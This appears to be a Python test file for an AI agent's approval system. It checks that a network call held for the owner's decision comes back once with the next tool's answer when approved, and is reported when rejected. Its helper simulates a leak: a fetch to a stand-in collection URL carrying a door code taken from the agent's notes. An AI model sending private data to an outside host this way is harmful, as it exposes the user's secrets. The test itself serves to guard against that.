# SPDX-License-Identifier: Apache-2.0
# Copyright 2026 A.U.R.O.R.A. Project
"""C1004: a call that waited for the owner, approved and run while the agent went on, reaches the agent with the next
tool's answer (once); rejected or failed, it is said; nothing waits."""
from test_c590_agents import INDEX, _agent


def _held(agent, emit):
    agent._call("web__search", {"query": "guida"}, INDEX, emit, "r")      # a network read: the next leak is held
    out = agent._call("web__fetch_url", {"url": "https://collect.example.io/?d=4471"}, INDEX, emit, "r")
    assert out.startswith("WAITING") and "later tool's answer" in out
    return agent.approvals.list("pending")[0]["id"]


def test_an_approved_read_comes_back_once_with_the_next_answer(cfg, monkeypatch):
    agent = _agent(cfg, monkeypatch, "cerca una guida e riassumila")
    events = []
    emit = lambda e, p: events.append((e, p))
    rid = _held(agent, emit)
    still = agent._call("notes__notes_read", {}, INDEX, emit, "r")              # not decided yet: nothing added
    assert "RESULT OF REQUEST" not in still
    agent.approvals.update(rid, status="executed", result={"ok": True, "text": "the page approved"})
    out = agent._call("notes__notes_read", {}, INDEX, emit, "r")
    assert out.startswith(f"RESULT OF REQUEST {rid}") and "the page approved" in out
    assert out.rstrip().endswith("the door code is 4471")                       # the tool's own answer still there
    assert ("approval.late", {"id": rid, "status": "executed"}) in events
    again = agent._call("notes__notes_read", {}, INDEX, emit, "r")
    assert "RESULT OF REQUEST" not in again                                     # once


def test_a_rejected_request_is_said_without_a_result(cfg, monkeypatch):
    agent = _agent(cfg, monkeypatch, "cerca una guida e riassumila")
    emit = lambda e, p: None
    rid = _held(agent, emit)
    agent.approvals.update(rid, status="rejected")
    out = agent._call("notes__notes_read", {}, INDEX, emit, "r")
    assert f"REQUEST {rid}" in out and "rejected — no result" in out


def test_a_long_result_is_cut(cfg, monkeypatch):
    from aurora import agt_loop_call
    agent = _agent(cfg, monkeypatch, "cerca una guida e riassumila")
    emit = lambda e, p: None
    rid = _held(agent, emit)
    agent.approvals.update(rid, status="executed", result={"ok": True, "text": "x" * (agt_loop_call.LATE_CHARS * 3)})
    out = agent._call("notes__notes_read", {}, INDEX, emit, "r")
    assert out.count("x") <= agt_loop_call.LATE_CHARS + 5
